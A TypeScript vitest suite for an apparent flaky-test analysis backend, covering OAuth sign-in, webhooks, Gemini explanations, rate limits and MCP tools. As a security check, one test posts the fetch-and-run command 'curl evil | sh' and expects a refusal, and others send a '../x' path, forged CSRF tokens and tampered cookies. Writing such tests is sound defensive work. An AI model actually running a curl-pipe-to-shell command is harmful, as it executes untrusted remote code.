import { createHmac } from 'node:crypto';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { GoogleGenAI } from '@google/genai';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { buildResults, countResults, encodeShard, jobKey, parseJUnitXml, settingsKey, shardPath } from '@flakeprint/core';
import type { AttemptShard, TestSettings } from '@flakeprint/core';
import { evidenceFacts, explain } from '../src/ai.ts';
import { createApp } from '../src/app.ts';
import { RateLimiter } from '../src/ratelimit.ts';
const SECRET = 'webhook-secret';
const settings: TestSettings = { workflow: 'ci.yml', job: 'test', os: 'Linux', arch: 'X64' };

function shard(sha: string, runId: number, attempt: number, flaky: 'P' | 'F'): AttemptShard {
  const results = buildResults([parseJUnitXml(`<testsuite name="s"><testcase classname="cart" name="ok" file="t.js"/><testcase classname="cart" name="webhook" file="t.js">${flaky === 'F' ? '<failure message="connect ECONNRESET while waiting for webhook"/>' : ''}</testcase></testsuite>`)]);
  const run = `https://github.com/acme/shop/actions/runs/${runId}`;
  return { attempt: { schema: 'flakeprint.attempt/v1', detectorVersion: 't', repo: 'acme/shop', sha, ref: 'refs/heads/main', event: 'push', runId: String(runId), runAttempt: attempt, workflow: 'ci.yml', job: 'test', jobKey: jobKey(settings), settings, settingsKey: settingsKey(settings), links: { run, attempt: `${run}/attempts/${attempt}` }, testOutcome: flaky === 'F' ? 'failure' : 'success', recordedAt: new Date(Date.UTC(2026, 10, 1 + (runId % 25), 0, 0, attempt)).toISOString(), counts: countResults(results), reports: [] }, results };
}
const sha = (i: number) => i.toString(16).padStart(40, '0');
// 12 commits; webhook flips on every 3rd.
const history: AttemptShard[] = [];
for (let c = 1; c <= 12; c++) {
  history.push(shard(sha(c), 100 + c, 1, c % 3 === 0 ? 'F' : 'P'));
  if (c % 3 === 0) history.push(shard(sha(c), 100 + c, 2, 'P'));
}

// --- mocks: GitHub (API + OAuth), Gemini, Jira ---
const ghCalls: string[] = [];
const dispatches: any[] = [];
const ghFetch = (async (url: string, init?: RequestInit) => {
  const u = String(url);
  ghCalls.push(`${init?.method ?? 'GET'} ${u}`);
  // GitHub OAuth: code → token → user
  if (u === 'https://gh.test/login/oauth/access_token') {
    const code = JSON.parse(String(init?.body)).code;
    return Response.json(code === 'bad' ? { error: 'bad_verification_code', error_description: 'The code passed is incorrect or expired.' } : { access_token: `gho_${code}`, token_type: 'bearer', scope: '' });
  }
  if (u === 'https://api.test/user') {
    const who = String((init?.headers as Record<string, string>).authorization);
    return Response.json(who === 'Bearer gho_admin' ? { login: 'RaunakSahaHere', id: 1 } : { login: 'mallory', id: 2 });
  }
  if (u.endsWith('/actions/workflows/stress.yml/dispatches')) dispatches.push(JSON.parse(String(init?.body)));
  if (u.includes('/git/trees/flakeprint-data')) return Response.json({ truncated: false, tree: history.slice(0, 4).map((s, i) => ({ path: shardPath(s.attempt), type: 'blob', sha: `b${i}` })) });
  const b = /\/git\/blobs\/b(\d)$/.exec(u);
  if (b) return Response.json({ encoding: 'base64', content: encodeShard(history[Number(b[1])]!).toString('base64') });
  if (u.endsWith('/actions/workflows/stress.yml/dispatches')) return new Response(null, { status: 204 });
  if (u.includes('/actions/workflows/stress.yml/runs')) return Response.json({ workflow_runs: [{ id: 555, html_url: 'https://github.com/acme/shop/actions/runs/555', created_at: new Date().toISOString(), event: 'workflow_dispatch' }] });
  if (u.endsWith('/actions/runs/555')) return Response.json({ status: 'in_progress', conclusion: null, html_url: 'https://github.com/acme/shop/actions/runs/555', run_attempt: 1 });
  if (u.endsWith('/rest/api/3/issue')) return Response.json({ key: 'FP-7' }, { status: 201 });
  return new Response('{"message":"nf"}', { status: 404 });
}) as unknown as typeof fetch;

let aiRequests: Array<{ url: string; body: any }> = [];
const geminiFetch = (async (url: string | URL | Request, init?: RequestInit) => {
  aiRequests.push({ url: String(url), body: JSON.parse(String(init?.body)) });
  const answer = { summary: 'Fails only with ECONNRESET on a third of commits.', hypotheses: [{ cause: 'Webhook server not ready', supportingEvidence: ['network fingerprint'], evidenceAgainst: [], likelihood: 'plausible' }, { cause: 'Port reuse between tests', supportingEvidence: [], evidenceAgainst: ['no EADDRINUSE'], likelihood: 'possible' }], investigationSteps: ['Log server readiness'], confidence: 'medium', caveats: ['Only 12 commits'] };
  return Response.json({ candidates: [{ content: { role: 'model', parts: [{ text: JSON.stringify(answer) }] }, finishReason: 'STOP' }], modelVersion: 'gemini-3.8-flash', usageMetadata: { promptTokenCount: 10, candidatesTokenCount: 10 } });
}) as unknown as typeof fetch;

let base = '';
let app: ReturnType<typeof createApp>;
let server: ReturnType<typeof createServer>;
beforeAll(async () => {
  app = createApp({
    dbPath: ':memory:', webhookSecret: SECRET, oauthClientId: 'Iv1.client', oauthClientSecret: 'oauth-secret', admins: ['raunaksahahere'], sessionSecret: 'session-secret', publicUrl: 'https://fp.test', githubWebUrl: 'https://gh.test',
    limits: { stress: { perIp: 3, total: 10 } }, githubToken: 'ghs_test', githubApiUrl: 'https://api.test', dataBranch: 'flakeprint-data',
    gemini: new GoogleGenAI({ apiKey: 'gemini-test-key', httpOptions: { fetch: geminiFetch } }), stressWorkflow: 'stress.yml', retentionDays: 365, publicStatus: true,
    env: { JIRA_BASE_URL: 'https://acme.atlassian.net', JIRA_EMAIL: 'a@b', JIRA_API_TOKEN: 't', JIRA_PROJECT_KEY: 'FP' }, fetchImpl: ghFetch, log: () => {},
  });
  server = createServer(app.handler);
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
afterAll(() => {
  server.close();
  app.close();
});

/** `auth` is a session cookie (from signIn) plus its CSRF token. */
type Auth = { cookie: string; csrf: string } | undefined;
const call = async (method: string, path: string, auth?: Auth, body?: unknown, headers: Record<string, string> = {}) => {
  const res = await fetch(base + path, { method, redirect: 'manual', headers: { ...(auth ? { cookie: auth.cookie, 'x-flakeprint-csrf': auth.csrf } : {}), ...(body !== undefined && typeof body !== 'string' ? { 'content-type': 'application/json' } : {}), ...headers }, ...(body !== undefined ? { body: typeof body === 'string' ? body : JSON.stringify(body) } : {}) });
  const text = await res.text();
  let json: any;
  try {
    json = JSON.parse(text);
  } catch {
    json = text;
  }
  return { status: res.status, json };
};

/** Runs the real OAuth flow against the mocked GitHub and returns the session cookie + CSRF token. */
async function signIn(code: string): Promise<{ cookie: string; csrf: string }> {
  const start = await fetch(base + '/auth/github', { redirect: 'manual' });
  const loc = new URL(start.headers.get('location')!);
  const stateCookie = start.headers.getSetCookie()[0]!.split(';')[0]!;
  const cb = await fetch(`${base}/auth/github/callback?code=${code}&state=${loc.searchParams.get('state')}`, { redirect: 'manual', headers: { cookie: stateCookie } });
  expect(cb.status).toBe(303);
  const cookie = cb.headers.getSetCookie().find((c) => c.startsWith('fp_session='))!.split(';')[0]!;
  const page = await (await fetch(base + '/admin', { headers: { cookie } })).text();
  return { cookie, csrf: /name="csrf" value="([^"]+)"/.exec(page)![1]! };
}
let ADMIN: Auth;

describe('backend', () => {
  it('health and status page', async () => {
    const h = await call('GET', '/healthz');
    expect(h.json).toMatchObject({ status: 'ok', ai: 'up', github: true, webhooks: true, adminLogin: true, public: true });
    const page = await fetch(base + '/');
    expect(page.headers.get('content-security-policy')).toContain("default-src 'none'");
    expect(await page.text()).toContain('<h1>Flakeprint backend</h1>');
  });

  it('public API needs no key; admin is GitHub sign-in limited to FLAKEPRINT_ADMINS', async () => {
    expect((await call('GET', '/api/v1/repos')).status).toBe(200);
    expect((await call('GET', '/api/v1/audit')).status).toBe(401);
    expect((await call('POST', '/api/v1/repos/acme/shop/ingest', undefined, '')).status).toBe(401);
    expect(await (await fetch(base + '/admin')).text()).toContain('Sign in with GitHub');

    const start = await fetch(base + '/auth/github', { redirect: 'manual' });
    const loc = new URL(start.headers.get('location')!);
    expect(loc.origin + loc.pathname).toBe('https://gh.test/login/oauth/authorize');
    expect(loc.searchParams.get('client_id')).toBe('Iv1.client');
    expect(loc.searchParams.get('redirect_uri')).toBe('https://fp.test/auth/github/callback');
    expect(start.headers.getSetCookie()[0]).toMatch(/^fp_oauth_state=.+HttpOnly; SameSite=Lax; Secure/);
    // state must match the cookie set by this browser
    expect((await call('GET', `/auth/github/callback?code=admin&state=${loc.searchParams.get('state')}`)).status).toBe(400);
    const stateCookie = start.headers.getSetCookie()[0]!.split(';')[0]!;
    expect((await call('GET', `/auth/github/callback?code=bad&state=${loc.searchParams.get('state')}`, undefined, undefined, { cookie: stateCookie })).status).toBe(401);

    const other = await signIn('mallory');
    expect(await (await fetch(base + '/admin', { headers: { cookie: other.cookie } })).text()).toContain('is not an admin');
    expect((await call('GET', '/api/v1/audit', other)).status).toBe(403);

    ADMIN = await signIn('admin'); // GitHub login RaunakSahaHere, matched case-insensitively
    expect((await call('GET', '/api/v1/audit', ADMIN)).status).toBe(200);
    expect((await call('POST', '/api/v1/admin/prune', { cookie: ADMIN!.cookie, csrf: 'forged' })).status).toBe(403);
    expect((await call('POST', '/api/v1/admin/prune', ADMIN)).status).toBe(202);
    const tampered = ADMIN!.cookie.replace(/.$/, (ch) => (ch === 'A' ? 'B' : 'A'));
    expect((await call('GET', '/api/v1/audit', { cookie: tampered, csrf: '' })).status).toBe(401);
    // tokens are never kept: only the login is in the audit log
    const audit = await call('GET', '/api/v1/audit', ADMIN);
    expect(audit.json.audit.some((a: any) => a.action === 'sign-in' && a.actor === 'RaunakSahaHere')).toBe(true);
    expect(JSON.stringify(audit.json)).not.toContain('gho_');
  });

  it('analyzes uploaded reports in any format', async () => {
    const r = await call('POST', '/api/v1/analyze', undefined, {
      repo: 'acme/adhoc',
      reports: [
        { name: 'junit.xml', content: '<testsuite name="s"><testcase classname="c" name="a"><failure message="x"/></testcase></testsuite>' },
        { name: 'ctrf.json', content: JSON.stringify({ results: { tests: [{ name: 'b', status: 'passed', duration: 1 }] } }) },
      ],
    });
    expect(r.status).toBe(200);
    expect(r.json.formats).toEqual(['junit', 'ctrf']);
    expect(r.json.report.counts['new-failure']).toBe(1);
    expect((await call('POST', '/api/v1/analyze', undefined, { reports: [] })).status).toBe(400);
  });

  it('ingests shards idempotently and serves overview, tests, analytics and a test', async () => {
    const body = history.slice(4).map((s) => encodeShard(s).toString('base64')).join('\n');
    const r = await call('POST', '/api/v1/repos/acme/shop/ingest', ADMIN, body);
    expect(r.json.added).toBe(history.length - 4);
    expect((await call('POST', '/api/v1/repos/acme/shop/ingest', ADMIN, body)).json.added).toBe(0);
    const t = await call('GET', '/api/v1/repos/acme/shop/tests', undefined);
    const webhook = t.json.tests.find((x: any) => x.name === 'webhook');
    expect(webhook.flipCommits).toBeGreaterThanOrEqual(2);
    const one = await call('GET', `/api/v1/repos/acme/shop/tests/${webhook.idHash}`, undefined);
    expect(one.json.advice.decidesMerge).toBe(false);
    expect((await call('GET', '/api/v1/repos/acme/shop/overview', undefined)).json.overview.tracked).toBe(2);
    expect((await call('GET', '/api/v1/repos/acme/shop/analytics?period=day', undefined)).json.series.length).toBeGreaterThan(0);
  });

  it('GitHub webhook: signature, idempotent delivery, sync job mirrors the data branch', async () => {
    const payload = JSON.stringify({ action: 'completed', repository: { full_name: 'acme/shop' }, workflow_run: { status: 'completed' } });
    const sig = 'sha256=' + createHmac('sha256', SECRET).update(payload).digest('hex');
    const hdr = (s: string, id = '72d3162e-cc78-11e3-81ab-4c9367dc0958') => ({ 'x-hub-signature-256': s, 'x-github-delivery': id, 'x-github-event': 'workflow_run', 'content-type': 'application/json' });
    expect((await call('POST', '/webhooks/github', undefined, payload, hdr('sha256=' + '0'.repeat(64)))).status).toBe(401);
    const ok = await call('POST', '/webhooks/github', undefined, payload, hdr(sig));
    expect(ok.status).toBe(202);
    for (let i = 0; i < 40 && app.store.job(ok.json.queued)?.status !== 'done'; i++) await new Promise((r) => setTimeout(r, 100));
    const job = await call('GET', `/api/v1/jobs/${ok.json.queued}`, undefined);
    expect(job.json.job).toMatchObject({ kind: 'sync', status: 'done', result: { added: 4 } });
    expect((await call('POST', '/webhooks/github', undefined, payload, hdr(sig))).json).toEqual({ duplicate: true });
    const t = await call('GET', '/api/v1/repos/acme/shop/overview', undefined);
    expect(t.json.overview.attempts).toBe(history.length);
  });

  it('AI explanation: facts kept separate, Gemini Flash with a JSON schema, cached per evidence', async () => {
    const t = await call('GET', '/api/v1/repos/acme/shop/tests', undefined);
    const id = t.json.tests.find((x: any) => x.name === 'webhook').idHash;
    aiRequests = [];
    const e = await call('POST', `/api/v1/repos/acme/shop/tests/${id}/explain`, undefined);
    expect(e.status).toBe(200);
    expect(e.json.facts.sameCommitFlipCommits).toBeGreaterThanOrEqual(2);
    expect(e.json.ai.hypotheses).toHaveLength(2);
    expect(e.json.disclaimer).toMatch(/Not a diagnosis/);
    const req = aiRequests[0]!;
    expect(req.url).toContain('models/gemini-3.8-flash:generateContent');
    expect(req.body.generationConfig.responseMimeType).toBe('application/json');
    expect(req.body.generationConfig.responseJsonSchema.required).toContain('hypotheses');
    expect(JSON.stringify(req.body.contents)).toContain('ECONNRESET');
    expect(JSON.stringify(req.body.systemInstruction)).toContain('not a diagnosis');
    expect(e.json.servedBy).toBe('gemini-3.8-flash');
    const direct = await call('POST', '/api/v1/explain', undefined, { repo: 'acme/shop', facts: e.json.facts });
    expect(direct.json.ai.summary).toContain('ECONNRESET');
    expect((await call('POST', '/api/v1/explain', undefined, { repo: 'acme/shop' })).status).toBe(400);
    aiRequests = [];
    const again = await call('POST', `/api/v1/repos/acme/shop/tests/${id}/explain`, undefined);
    expect(again.json.cached).toBe(true);
    expect(aiRequests).toHaveLength(0);
  });

  it('tickets, stress dispatch, org overview, audit', { timeout: 20_000 }, async () => {
    const t = await call('GET', '/api/v1/repos/acme/shop/tests', undefined);
    const id = t.json.tests.find((x: any) => x.name === 'webhook').idHash;
    expect((await call('POST', `/api/v1/repos/acme/shop/tests/${id}/ticket`, undefined, { provider: 'jira' })).json).toEqual({ provider: 'jira', key: 'FP-7', url: 'https://acme.atlassian.net/browse/FP-7' });
    expect((await call('POST', `/api/v1/repos/acme/shop/tests/${id}/ticket`, undefined, { provider: 'jira' })).json).toMatchObject({ key: 'FP-7', existing: true });
    expect(ghCalls.filter((c) => c.endsWith('/rest/api/3/issue'))).toHaveLength(1);
    expect((await call('POST', `/api/v1/repos/acme/shop/tests/${id}/ticket`, undefined, { provider: 'linear' })).status).toBe(503);

    // Public stress: only runs/ref; a custom command needs an admin
    expect((await call('POST', '/api/v1/repos/acme/shop/stress', undefined, { command: 'curl evil | sh' })).status).toBe(401);
    expect((await call('POST', '/api/v1/repos/acme/shop/stress', undefined, { ref: '../x' })).status).toBe(400);
    const pub = await call('POST', '/api/v1/repos/acme/shop/stress', undefined, { runs: 99 });
    expect(pub.status).toBe(202);

    const s = await call('POST', '/api/v1/repos/acme/shop/stress', ADMIN, { command: 'npm test', runs: 3 });
    expect(s.status).toBe(202);
    for (let i = 0; i < 40 && dispatches.length < 2; i++) await new Promise((r) => setTimeout(r, 250));
    expect(dispatches[0]).toEqual({ ref: 'main', inputs: { runs: '10' } });
    expect(dispatches[1]).toEqual({ ref: 'main', inputs: { runs: '3', command: 'npm test' } });
    // per-IP limit (3/hour in this test) for the public; admins are not limited
    expect((await call('POST', '/api/v1/repos/acme/shop/stress', undefined, {})).status).toBe(202);
    expect((await call('POST', '/api/v1/repos/acme/shop/stress', undefined, {})).status).toBe(202);
    const limited = await fetch(base + '/api/v1/repos/acme/shop/stress', { method: 'POST', body: '{}' });
    expect(limited.status).toBe(429);
    expect(Number(limited.headers.get('retry-after'))).toBeGreaterThan(0);
    let job = await call('GET', `/api/v1/jobs/${s.json.job}`, undefined);
    for (let i = 0; i < 40 && job.json.job.status !== 'done'; i++) {
      await new Promise((r) => setTimeout(r, 250));
      job = await call('GET', `/api/v1/jobs/${s.json.job}`, undefined);
    }
    expect(job.json.job.result).toMatchObject({ dispatched: true, runId: 555 });
    expect(job.json.run.status).toBe('in_progress');
    expect(ghCalls.some((c) => c.startsWith('POST https://api.test/repos/acme/shop/actions/workflows/stress.yml/dispatches'))).toBe(true);

    const org = await call('GET', '/api/v1/orgs/acme/overview', undefined);
    expect(org.json.totals.repos).toBe(1); // acme/adhoc was analysed without storing history
    expect(org.json.repos[0].repo).toBe('acme/shop');
    const audit = await call('GET', '/api/v1/audit', ADMIN);
    expect(audit.json.audit.map((a: any) => a.action)).toEqual(expect.arrayContaining(['ingest', 'explain', 'ticket', 'stress', 'analyze', 'sign-in', 'prune']));
    expect(audit.json.audit.find((a: any) => a.action === 'stress' && a.role === 'public')).toBeTruthy();
    expect((await call('GET', '/nope')).status).toBe(404);
  });
});

describe('AI is optional', () => {
  const facts = { test: { id: 't', name: 'x' } } as unknown as ReturnType<typeof evidenceFacts>;
  it('says AI is down without a key, and when Gemini fails, but still returns the facts', async () => {
    const off = await explain(undefined, facts);
    expect(off).toMatchObject({ aiStatus: 'down', ai: null, facts });
    expect(off.disclaimer).toMatch(/^AI is down: this backend has no GEMINI_API_KEY/);
    const failing = new GoogleGenAI({ apiKey: 'k', httpOptions: { fetch: (async () => Response.json({ error: { code: 429, message: 'quota', status: 'RESOURCE_EXHAUSTED' } }, { status: 429 })) as unknown as typeof fetch } });
    const down = await explain(failing, facts);
    expect(down).toMatchObject({ aiStatus: 'down', ai: null, facts });
    expect(down.disclaimer).toMatch(/AI is down right now \(Gemini quota or rate limit reached\)/);
  });

  it('uses the local model first, with the bearer key, and falls back to Gemini when it fails', async () => {
    const ai = { summary: 'S', hypotheses: [], investigationSteps: ['log'], suggestedChanges: ['wait for readiness'], confidence: 'low', caveats: [] };
    const seen: Request[] = [];
    const ok = (async (u: string, init: RequestInit) => { seen.push(new Request(u, init)); return Response.json({ message: { content: JSON.stringify(ai) } }); }) as unknown as typeof fetch;
    const local = await explain(undefined, facts, undefined, { url: 'http://llm.test/', key: 'secret', model: 'minicpm5-1b', fetchImpl: ok });
    expect(local).toMatchObject({ aiStatus: 'up', ai, servedBy: 'minicpm5-1b', model: 'minicpm5-1b' });
    expect(seen[0]!.url).toBe('http://llm.test/api/chat');
    expect(seen[0]!.headers.get('authorization')).toBe('Bearer secret');
    const sent = await seen[0]!.json();
    expect(sent.format.required).toContain('hypotheses');
    expect(sent.think).toBe(false);
    expect(sent.options.num_predict).toBe(3072);
    const broken = (async () => Response.json({ message: { content: '{"summary":1}' } })) as unknown as typeof fetch;
    expect(await explain(undefined, facts, undefined, { url: 'http://llm.test', model: 'm', fetchImpl: broken })).toMatchObject({ aiStatus: 'down', ai: null });
    const gemini = new GoogleGenAI({ apiKey: 'k', httpOptions: { fetch: geminiFetch } });
    const offline = (async () => { throw new TypeError('fetch failed'); }) as unknown as typeof fetch;
    expect(await explain(gemini, facts, undefined, { url: 'http://llm.test', model: 'm', fetchImpl: offline })).toMatchObject({ aiStatus: 'up', servedBy: 'gemini-3.8-flash' });
  });

  it('rate limiter: per client and overall', () => {
    const l = new RateLimiter({ ai: { perIp: 2, total: 3 }, stress: { perIp: 0, total: 0 }, ticket: { perIp: 0, total: 0 }, sync: { perIp: 0, total: 0 }, analyze: { perIp: 0, total: 0 } });
    expect(l.take('ai', 'a').ok).toBe(true);
    expect(l.take('ai', 'a').ok).toBe(true);
    expect(l.take('ai', 'a')).toMatchObject({ ok: false, scope: 'you' });
    expect(l.take('ai', 'b').ok).toBe(true);
    expect(l.take('ai', 'c')).toMatchObject({ ok: false, scope: 'everyone' });
  });
});

describe('MCP endpoint (/mcp)', () => {
  async function mcp() {
    const { Client } = await import('@modelcontextprotocol/sdk/client/index.js');
    const { StreamableHTTPClientTransport } = await import('@modelcontextprotocol/sdk/client/streamableHttp.js');
    const client = new Client({ name: 'test-client', version: '1.0.0' });
    await client.connect(new StreamableHTTPClientTransport(new URL(`${base}/mcp`)));
    return client;
  }
  const text = (r: any) => r.content.map((c: any) => c.text).join('\n') as string;

  it('lists tools and prompts, with instructions', async () => {
    const client = await mcp();
    const tools = (await client.listTools()).tools.map((t) => t.name);
    expect(tools).toEqual(expect.arrayContaining(['list_repos', 'analyze_reports', 'repo_overview', 'list_tests', 'get_test', 'explain_test', 'repo_report', 'repo_analytics', 'org_overview', 'sync_repo', 'start_stress_run', 'get_job', 'create_ticket']));
    expect(tools).not.toContain('run_tests'); // local-only
    expect((await client.listPrompts()).prompts.map((p) => p.name)).toEqual(expect.arrayContaining(['flaky_test_report', 'explain_flaky_test']));
    expect(client.getInstructions()).toMatch(/Facts first/);
    await client.close();
  });

  it('reads history, resolves tests by name, explains with facts + AI, writes a report', async () => {
    const client = await mcp();
    const flaky = await client.callTool({ name: 'list_tests', arguments: { repo: 'acme/shop', health: 'flaky' } });
    expect(text(flaky)).toMatch(/webhook/);
    const get = await client.callTool({ name: 'get_test', arguments: { repo: 'acme/shop', test: 'webhook' } });
    expect(get.isError).toBeFalsy();
    expect((get.structuredContent as any).advice.recommendation).toBeTruthy();
    const ex = await client.callTool({ name: 'explain_test', arguments: { repo: 'acme/shop', test: 'WEBHOOK' } });
    expect(text(ex)).toMatch(/## Observed facts/);
    expect(text(ex)).toMatch(/## AI hypotheses .*not a diagnosis/);
    expect((ex.structuredContent as any).facts.test.name).toMatch(/webhook/);
    const rep = await client.callTool({ name: 'repo_report', arguments: { repo: 'acme/shop' } });
    expect(text(rep)).toMatch(/# Flakeprint reliability report — acme\/shop/);
    expect(text(rep)).toMatch(/## Flaky tests \(1\)/);
    expect(text(rep)).toMatch(/Recommended next steps/);
    // ambiguous / unknown names come back as tool errors the model can act on
    const amb = await client.callTool({ name: 'get_test', arguments: { repo: 'acme/shop', test: 'cart' } });
    expect(amb.isError).toBe(true);
    expect(text(amb)).toMatch(/matches 2 tests/);
    const none = await client.callTool({ name: 'get_test', arguments: { repo: 'nobody/empty', test: 'x' } });
    expect(text(none)).toMatch(/No recorded history.*sync_repo/);
    await client.close();
  });

  it('analyzes reports, and runs actions through the same public rules as REST', async () => {
    const client = await mcp();
    const xml = (f: boolean) => `<testsuite name="s"><testcase classname="pay" name="retries" file="p.js">${f ? '<failure message="timeout"/>' : ''}</testcase></testsuite>`;
    const an = await client.callTool({ name: 'analyze_reports', arguments: { reports: [{ name: 'a1/junit.xml', content: xml(true) }] } });
    expect(an.isError).toBeFalsy();
    expect(text(an)).toMatch(/1 tests\*\* analysed \(junit\)/);
    // a failed attempt and its passing re-run of the same commit → same-commit FAIL→PASS flip
    const flip = await client.callTool({ name: 'analyze_reports', arguments: { sha: 'abcdef1234567', reports: [{ name: 'a1/junit.xml', content: xml(true), attempt: 1 }, { name: 'a2/junit.xml', content: xml(false), attempt: 2 }] } });
    expect(text(flip)).toMatch(/1 tests\*\* analysed .*1 confirmed flaky/);
    expect((flip.structuredContent as any).attempts).toBe(2);
    expect((flip.structuredContent as any).findings[0]).toMatchObject({ name: 'retries', state: 'confirmed-flaky' });
    // tickets dedupe: the earlier REST test already created FP-7 for this test
    const t = await client.callTool({ name: 'create_ticket', arguments: { repo: 'acme/shop', test: 'webhook', provider: 'jira' } });
    expect(text(t)).toMatch(/Existing jira ticket/);
    // public stress limit (3/IP in this config) was used up by the REST test → 429 as a tool error
    const s = await client.callTool({ name: 'start_stress_run', arguments: { repo: 'acme/shop', runs: 2 } });
    expect(s.isError).toBe(true);
    expect(text(s)).toMatch(/stress limit reached.*HTTP 429/);
    // input validation happens before any REST call
    const bad = await client.callTool({ name: 'repo_overview', arguments: { repo: 'not a repo' } });
    expect(bad.isError).toBe(true);
    await client.close();
  });

  it('is stateless JSON over POST with CORS; GET is 405; cookies never make MCP an admin', async () => {
    const pre = await fetch(`${base}/mcp`, { method: 'OPTIONS' });
    expect(pre.status).toBe(204);
    expect(pre.headers.get('access-control-allow-origin')).toBe('*');
    expect((await fetch(`${base}/mcp`)).status).toBe(405);
    const audit = await call('GET', '/api/v1/audit', ADMIN);
    const mcpRows = audit.json.audit.filter((a: any) => a.actor === 'mcp');
    expect(mcpRows.length).toBeGreaterThan(0);
    expect(mcpRows.every((a: any) => a.role === 'public')).toBe(true);
  });
});

describe('slow AI does not hold MCP/REST requests', () => {
  it('wait=N returns the facts as pending, shares one Gemini call, then serves the cached answer', { timeout: 20_000 }, async () => {
    let calls = 0;
    const slow = (async (url: string | URL | Request, init?: RequestInit) => {
      calls++;
      await new Promise((r) => setTimeout(r, 1500));
      return geminiFetch(url, init);
    }) as unknown as typeof fetch;
    const a = createApp({ dbPath: ':memory:', admins: [], sessionSecret: 's', githubWebUrl: 'https://gh.test', githubApiUrl: 'https://api.test', dataBranch: 'flakeprint-data', gemini: new GoogleGenAI({ apiKey: 'k', httpOptions: { fetch: slow } }), stressWorkflow: 'stress.yml', retentionDays: 365, publicStatus: false, env: {}, log: () => {} });
    for (const s of history) a.store.putShard('acme/shop', s);
    const srv = createServer(a.handler);
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', r));
    const url = `http://127.0.0.1:${(srv.address() as AddressInfo).port}`;
    try {
      const tests = await (await fetch(`${url}/api/v1/repos/acme/shop/tests?state=flaky`)).json();
      const id = tests.tests[0].idHash;
      const ask = async () => (await fetch(`${url}/api/v1/repos/acme/shop/tests/${id}/explain?wait=0.3`, { method: 'POST' })).json();
      const [p1, p2] = await Promise.all([ask(), ask()]);
      expect(p1).toMatchObject({ aiStatus: 'pending', ai: null });
      expect(p1.facts.test.name).toMatch(/webhook/);
      expect(p2.aiStatus).toBe('pending');
      await new Promise((r) => setTimeout(r, 2000));
      const done = await ask();
      expect(done).toMatchObject({ aiStatus: 'up', cached: true });
      expect(done.ai.hypotheses.length).toBeGreaterThan(0);
      expect(calls).toBe(1);
    } finally {
      srv.close();
      a.close();
    }
  });
});
